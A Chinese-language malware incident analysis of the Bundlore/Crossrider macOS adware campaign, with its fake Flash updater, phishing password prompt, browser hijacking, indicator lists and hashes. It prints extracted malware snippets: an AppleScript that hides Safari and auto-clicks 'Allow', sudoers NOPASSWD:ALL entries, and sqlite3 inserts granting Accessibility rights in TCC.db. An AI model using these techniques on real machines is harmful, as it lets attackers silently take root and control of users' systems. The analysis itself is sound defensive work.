# [事件] Bundlore伪装播放器升级磁盘映像诱导右键绕过拦截与描述文件锁死搜索策略案

* **攻击类型**：macOS 恶意广告软件与系统级持久化劫持（恶意 Chrome 扩展重定向、伪造 Adobe Flash 更新磁盘映像、资源分叉隐藏 `.app`、伪造系统密码认证框骗取明文管理员密码、篡改 `/etc/sudoers` 免密提权、注入 `TCC.db` 辅助功能权限、AppleScript 隐蔽授权及安装 `.mobileconfig` 配置描述文件锁死浏览器搜索策略）
* **活跃时间与地区**：2020 年 2 月（Malwarebytes Labs 披露，指出 Crossrider/Bundlore 已活跃 6～7 年，Mac 威胁中 99%+ 为广告软件与 PUP，2019 年部分 Mac 广告软件流行度高于多数 Windows 威胁）至 2020 年 6 月（VMware TAU 披露最新样本分析，远程脚本拉取于 2020 年 6 月 2 日）· 全球范围
* **涉事软件与样本**：
  * **恶意家族与检出名**：`Crossrider` / `Bundlore` / `SurfBuyer`（Malwarebytes 检出为 `Adware.Crossrider`）；关联品牌集涵盖 `flashmall`、`webshoppers`、`webshoppy`、`smartshoppy`、`shoptool`、`shoppytool`、`coolshopper`、`easyshopper`、`liveshoppers`、`smart-shoppy`、`easy-shopper`、`bestwebshoppers`、`hotshoppy`、`bestsmartshoppers`、`myshopmate`、`myshopbot`、`surfmate`、`surfbuyer`、`couponizer`、`shoppinizer`、`shopperify`、`mycouponize`、`myshopcoupon`、`mycouponsmart`（共 24 个品牌字串）
  * **伪装载体与组件**：`AdobeFlashPlayer.zip` / `AdobeFlashPlayer.dmg`、`Install.command`、`mm-install-macos.app`、`webtools.app`、`SearchMine`、`MyCouponsmart`（Chrome 扩展 ID：`lfbenaabfliihodeianphjhhhcjgddlh`）、`Search Manager`、`mediaDownloader`、`UpToDateMac`、`MyMacUpToDate`、`EscrowSecurityAlert`、`Advanced Mac Tuneup`、`PingTrusteer`、`macOSOTA`、`Periodikal`、`AdminPrefs`（`profile.mobileconfig`）
  * **涉诈域名与下载/跟踪 C2**：
    * 扩展与载荷分发：`http://download.mycouponsmartmac.com`（按唯一 GUID 动态下发不同哈希 `.crx`）、`http://cshus.albertbucket.icu/`（虚假 Flash 更新页）、`http://cdn.mycouponsmartmac.com/download/Mac/InstallerResources/pwr.zip`、`http://cdn.myshopcouponmac.com/download/Mac/InstallerResources/wt.zip`、`http://dl.searchmine.net/download/Mac/InstallerResources/unified/SearchMine/imsearch.tar.gz`、`http://service.macinstallerinfo.com/Mac/getInstallScript/scripts/bin/iwt.bin`、`http://software.macsoftwareserver05.com`、`http://events.blitzbarbara.win`、`http://request.pingtrusteer.com/macCheckForUpdates`、`http://download.shoptimizelymac.com`、`mackeeperaffiliates.com`、`http://www.weknow.ac`、`http://client.mm-bq.host`、`mmp.myshopcouponmac.com`、`*.macmymacupdater.com`、`*.mycouponizemac.com`、`*.shopperifymac.com`、`*.shoppinizermac.com`、`*.couponizermac.com`、`*.surfbuyermac.com`、`*.surfmatemac.com`、`*.myshopbotmac.com`、`*.myshopmatemac.com`、`*.bestsmartshoppersmac.com`
  * **高危权限与系统篡改对象**：管理员明文密码（`root` 提权）、`/etc/sudoers`（`NOPASSWD`）、`TCC.db`（`kTCCServiceAccessibility` 辅助功能控制权限）、系统配置描述文件（`.mobileconfig`）、`/Library/ManagedPreferences/<user>/`（Chrome `ExtensionInstallForceList` 强制扩展策略）、LaunchAgents / LaunchDaemons
  * **SHA-256 / MD5 哈希**：
    * VMware 样本：`Sample .crx` SHA-256 `5bbdf331b270973e9987e0163a319ef8c12bb3421e69018629cdd85bee77ff3d`；`AdobeFlashPlayer.zip` SHA-256 `98bbcced1edf5ee4d781664b8fe722262aefd1cc4e7aa22a271aa9720de56c15`；`AdobeFlashPlayer.dmg` SHA-256 `f425e6b6ac74b2b3b2c8b20b56641dfa8bcdd325b3bcabe023970855cc7f129e`（MD5 `2ffe27f6e3ad0af3b90cf8010d32346b`）；`Sample mach-o binary` SHA-256 `d44e579ca410fbe04a15e7f10c7c4fffbc758ebb589e8bfd93e7a455ef631490`（MD5 `59fed4536a17b5dc39f2d81c04dfbcf1`）
    * Malwarebytes 样本：`searchmine.sh` (`441fa62645591b2aa1b853ebfa51fe5bb36e6464ad3a4ff58a0b8297bea851d9`)、`mm-install-macos` (`ee94315a1099a982a2b61878a64ee6fe9134e544cdcae565995948a8ca843e51`)、`webtools` (`888a1f9dfadde892496a3214ceb2a5a62a3997381ba6dbcd4e741d033352fd31`)、`imsearch.tar.gz` (`e07c9e59f7621eead7300cfe264a2d24a7749d592d8a2b32c48125eadf293f08`)、`install.sh` (`591919f7b5ced77431990e7e9f257ce049f1fb2f93e9cdcb19b5400060518031`)、`iwt.bin` (`168d9c1a06ab3f633e6fc724834ad8a9f4dc3c71945a34342347ce0df042a361`)、`gui_scripting.sh` (`df402cf21e5f78e55050d7ee14c050869d477faaeb58ab841f5992a0638a4a9f`)、`installSafariExtension` (`212a954a7b67e851063daa2acabe841e8e54a4c29ca4f1fc096a160f1764aa14`)、`installSafariHpNt` (`18b449b7d25733557d305b8a8ae9b331e628ec892996a83a39cb74bf2a7eca9a`)、`update_legacy_chrome.py` (`b5ac18d3ea66dfad4baf02efad1a2f27f8134a2cd0f3c1d78e44d49bed613064`)、`updatePreferences.py` (`6180666302bbf8032801d0aec6df08fbd27349c9d628f3a3dd7295256bf751b6`)

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：扩展重定向与虚假 Adobe Flash 更新诱导下载

* **行为序列与强迫交互**：
  1. **恶意扩展与初始脚本入口**：受害者通过 `http://download.mycouponsmartmac.com`（按唯一 GUID 分配不同哈希 `.crx`）安装 `MyCouponsmart` 恶意 Chrome 扩展，扩展注入 `chrome-extension://background.js` 在浏览器内弹出广告并重定向页面（另一已知入口来自“weknow”卸载器内链向约 300 行的第一阶段 Shell 脚本）。
  2. **诱导下载虚假 Flash 更新**：浏览器被重定向至 `http://cshus.albertbucket.icu/`，页面伪装提供 Adobe Flash Player 更新下载（底部附带小字免责声明称安装器可能推荐额外“免费软件”且与 Adobe Flash 无关），触发下载 `AdobeFlashPlayer.zip`；随后浏览器立即再次跳转到诱导下载另一款 Chrome 扩展 `"Search Manager"` 的页面。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（虚假 Flash 更新页底部免责声明及后续重定诱导页）】**
> * 虚假 Flash 更新页面底部声明安装程序可能会建议安装额外的“免费软件推荐”（`"free software offers"`），且从该站点下载的 Flash Player 与 Adobe Flash 无关联。
> * 脚本执行后浏览器立即跳转至另一网站，声称启动磁盘几乎已满（`"Startup Disk is almost full"`），诱导用户下载安装所谓的系统“清理”软件，部分重定向最终经由 `mackeeperaffiliates.com` 导流至下载页。

#### 阶段 2：定制磁盘映像挂载与资源分叉提取载荷

* **行为序列与强迫交互**：
  1. **挂载伪装安装镜像**：`AdobeFlashPlayer.zip` 解压出的 `AdobeFlashPlayer.dmg` 自动挂载后，窗口内并不包含传统软件安装器，而是展示带有引导图式的界面及指向挂载卷内安装脚本 `Install.command` 的别名快捷方式，引导用户点击或右键打开执行以完成安装。
  2. **从资源分叉提取 `mm-install-macos.app`**：`Install.command` 利用 macOS 废弃但仍兼容的扩展属性机制（`com.apple.ResourceFork`），从自身资源分叉末尾 `254 KB` 中解压并解包隐藏的 macOS `.app` 载荷至临时目录，随后在后台启动主安装程序 `mm-install-macos.app`（Malwarebytes 观测到的版本则从 `http://cdn.mycouponsmartmac.com/download/Mac/InstallerResources/pwr.zip` 拉取 `mm-install-macos.app`）。
* **真实诱骗原话 / 界面文案**：原文未披露磁盘映像背景引导图的具体逐字文本。

#### 阶段 3：伪造系统认证对话框骗取明文管理员密码

* **行为序列与强迫交互**：
  1. **弹出高仿系统提权对话框**：`mm-install-macos.app` 的唯一核心任务是伪造系统级认证弹窗（带有系统锁与安装包图标），谎称 Mac 需要更新以提升兼容性，诱导用户输入当前管理员密码。
  2. **截获明文密码并遮蔽桌面**：用户输入的管理员密码以明文形式回传给后台安装脚本；此后安装进程（如 `webtools.app` 及后续更新脚本）在取得 `root` 权限执行安装期间会遮蔽屏幕或将 Dock 设为隐藏模式并令桌面图标暂时消失，防止用户察觉异常。
* **真实诱骗原话 / 界面文案**：

> **【mm-install-macos.app 伪造系统认证弹窗原话】**
> * `"Your Mac needs to be updated to improve compatiblity."`（“您的 Mac 需要更新以提高兼容性。”——注：恶意弹窗原文将 compatibility 拼写为 `compatiblity`）
> * `"Enter your password to allow this."`（“输入您的密码以允许此操作。”）

![阶段 3 实景（报告原图）：mm-install-macos.app 弹出的高仿 macOS 系统认证弹窗，假借兼容性更新诱骗输入系统管理员明文密码](../../../../assets/report_screenshots/p1_perm/www-malwarebytes-com-3249808a66_6cf6b62b.png)

#### 阶段 4：系统版本分流、篡改 `sudoers`/`TCC.db` 与静默安装扩展

* **行为序列与强迫交互**：
  1. **收集系统指纹**：脚本对设备序列号计算 MD5 作为唯一标识，采集用户名、IP、macOS 版本、Safari/Chrome 版本、`/Applications` 列表、已安装 LaunchAgents/LaunchDaemons、系统配置描述文件及 macOS Malware Removal Tool（MRT）版本并上传至追踪服务器（如 `mmp.myshopcouponmac.com`）。
  2. **按 macOS 版本分流劫持浏览器**：
     * **macOS 10.11 及以上**：使用骗取的密码以 `root` 权限运行 `webtools.app`（`wt.zip`），遮挡屏幕并复制一份 Safari 副本进行篡改（破坏其代码签名但利用系统检查局限仍可运行），打开后自动启用恶意 Safari 扩展再删除副本，使正版 Safari 误以为扩展已获授权。
     * **macOS 10.10 及更早系统**：拉取 `imsearch.tar.gz` 执行超 900 行的 `install.sh`，运行 AppleScript 开启全控件键盘访问辅助功能、将 Safari 窗口移至屏幕外 `{0, 0, -1000, -1000}` 并隐藏进程，随后自动点击扩展安装确认弹窗的按钮 1（`"Allow"`）；接着下载 `iwt.bin` 安装应用组件并执行近 750 行 Shell 脚本篡改浏览器。
  3. **篡改 `/etc/sudoers` 与 `TCC.db`**：在 `/etc/sudoers` 中为安装组件（如 `MyMacUpToDate`、`UpToDateMac`、`PingTrusteer`）添加 `NOPASSWD` 规则，甚至写入 `<user> ALL=(ALL) NOPASSWD:ALL` 赋予用户进程无密码 `root` 权限（一旦写入失败还会破坏 `sudoers` 导致系统无法正常 `sudo`）；在 macOS 10.11/10.12 等旧系统上直接通过 `sqlite3` 修改 `TCC.db`，向 `com.apple.Terminal`、`/bin/bash`、`/bin/sh`、`/usr/bin/sudo`、`${TMPDIR}/.tmpma/installOffers.sh` 及多个恶意组件注入 `kTCCServiceAccessibility` 辅助功能控制权限。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的新增诱骗话术（安装过程主要通过遮屏、隐藏 Dock 及移出屏幕静默完成）。

#### 阶段 5：安装配置描述文件锁死搜索策略与隐藏持久驻留

* **行为序列与强迫交互**：
  1. **静默安装 `.mobileconfig` 与托管偏好设置**：获取 `root` 权限的脚本动态下载名为 `AdminPrefs`（`profile.mobileconfig`）的配置描述文件模板，填入域名和搜索参数后通过命令行静默安装，同时向 `/Library/ManagedPreferences/<user>/` 写入 plist 配置文件。
  2. **锁死浏览器主页、搜索引擎与强制扩展**：已安装的描述文件彻底锁定 Safari 与 Chrome 的主页、新标签页及默认搜索引擎设置，用户在移除描述文件前无法在浏览器内修改；同时利用 Chrome 企业管理键 `ExtensionInstallForceList` 强制静默安装 `MyCouponsmart`（`lfbenaabfliihodeianphjhhhcjgddlh`，指向 `http://download.shoptimizelymac.com`），使普通用户乃至管理员都无法直接在 Chrome 扩展管理界面卸载或禁用该扩展。
  3. **隐藏目录持久化与每日静默推包**：在用户隐藏应用目录 `/Users/<user>/Applications/`（而非常规 `/Applications`）落地 `PingTrusteer`、`macOSOTA`、`Periodikal`、`mediaDownloader`、`EscrowSecurityAlert`、`Advanced Mac Tuneup` 等程序并部署 LaunchAgents/LaunchDaemons；`PingTrusteer` 每日访问 `http://request.pingtrusteer.com/macCheckForUpdates` 拉取更新脚本，借 `root` 免密权限在无弹窗及无 Gatekeeper 提示的情况下静默部署任意新软件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增界面诱骗文案（配置描述文件及 `ExtensionInstallForceList` 均在 `root` 权限下静默写入系统策略）。

---


![阶段 1 实景（报告原图）：MyCouponsmart 1.0 恶意 Chrome 扩展（ID: eiflboajjgponfocjhilhiplhhhffdoo）伪装购物助手卡片](../../../../assets/report_screenshots/p1_perm/blogs-vmware-com-42b14b405b_a6e4f701.png)

![阶段 1 实景（报告原图）：跳转至 cshus.albertbucket.icu 弹出的仿冒 Adobe Flash Player 更新弹窗、顶栏诱导条与伪造 Norton 续费告警](../../../../assets/report_screenshots/p1_perm/blogs-vmware-com-42b14b405b_9ebadc68.png)


![阶段 4 实景（报告原图）：WeKnow/Crossrider 植入系统以锁死双浏览器策略的配置描述文件 Payload_Template.mobileConfig](../../../../assets/report_screenshots/p1_perm/www-malwarebytes-com-3249808a66_b95e9697.png)

### 真实样本静态逆向与代码对抗特征

* **1. 关联品牌变量枚举（Malwarebytes 提取）**：
```bash
brands=(flashmall webshoppers webshoppy smartshoppy shoptool shoppytool coolshopper easyshopper liveshoppers smart-shoppy easy-shopper bestwebshoppers hotshoppy bestsmartshoppers myshopmate myshopbot surfmate surfbuyer couponizer shoppinizer shopperify mycouponize myshopcoupon mycouponsmart)
```

* **2. AppleScript 移出屏幕并隐蔽点击 Safari 扩展安装 `"Allow"` 按钮**：
```applescript
tell application "Safari" to set bounds of windows to {0, 0, -1000, -1000}
tell application "System Events"
    set visible of process "Safari" to false
    tell application process "Safari"
        set frontmost to true
        log "Clicking button 1 of sheet 1"
        tell window 1 to tell sheet 1 to click button 1
        delay 1
    end tell
end tell
```

* **3. `/etc/sudoers` 免密提权篡改条目**：
```text
someuser ALL=NOPASSWD:SETENV: /Users/someuser/Applications/MyMacUpToDate/MyMacUpToDate
someuser ALL=NOPASSWD:SETENV: /Users/someuser/Applications/UpToDateMac/UpToDateMac
someuser ALL=(ALL) NOPASSWD:ALL
<user> ALL=NOPASSWD: /Users/<user>/Applications/PingTrusteer/PingTrusteer
```

* **4. `TCC.db` SQLite 注入 `kTCCServiceAccessibility` 辅助功能权限（macOS 10.11 / 10.12）**：
```bash
if [[ "${osxVer}" == *"10.11"* ]] || [[ "${osxVer}" == *"10.12"* ]]; then
    /usr/bin/sqlite3 <
  .open '${TCCDB}'
  insert or replace into access values('kTCCServiceAccessibility','com.apple.Terminal',0,1,1,NULL,NULL);
  ...
  insert or replace into access values('kTCCServiceAccessibility','/bin/bash',1,1,1,NULL,NULL);
  insert or replace into access values('kTCCServiceAccessibility','/bin/sh',1,1,1,NULL,NULL);
  insert or replace into access values('kTCCServiceAccessibility','/usr/bin/sudo',1,1,1,NULL,NULL);
  insert or replace into access values('kTCCServiceAccessibility','${TMPDIR}/.tmpma/installOffers.sh',1,1,1,NULL,NULL);
  insert or replace into access values('kTCCServiceAccessibility','com.stubberify.mym',0,1,1,NULL,NULL);
  insert or replace into access values('kTCCServiceAccessibility','com.tostubornot.mym',0,1,1,NULL,NULL);
  insert or replace into access values('kTCCServiceAccessibility','com.trustedmac.service',0,1,1,NULL,NULL);
  insert or replace into access values('kTCCServiceAccessibility','com.autobots.transform',0,1,1,NULL,NULL);
  insert or replace into access values('kTCCServiceAccessibility','com.mm-install-macos.www',0,1,1,NULL,NULL);
  insert or replace into access values('kTCCServiceAccessibility','com.mm-installer-macos.www',0,1,1,NULL,NULL);
  .quit
  EOF
fi
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Mac adware is more sophisticated and dangerous than traditional Mac malware - Malwarebytes](https://www.malwarebytes.com/blog/news/2020/02/mac-adware-is-more-sophisticated-dangerous-than-traditional-mac-malware)
  * [TAU Threat Analysis: Bundlore (macOS) mm-install-macos - VMware](https://blogs.vmware.com/security/2020/06/tau-threat-analysis-bundlore-macos-mm-install-macos.html)
* [macOS Configuration Profiles & ExtensionInstallForcelist Manual Approval Abuse - HackTricks](https://hacktricks.wiki/en/macos-hardening/macos-auto-start-locations.html)
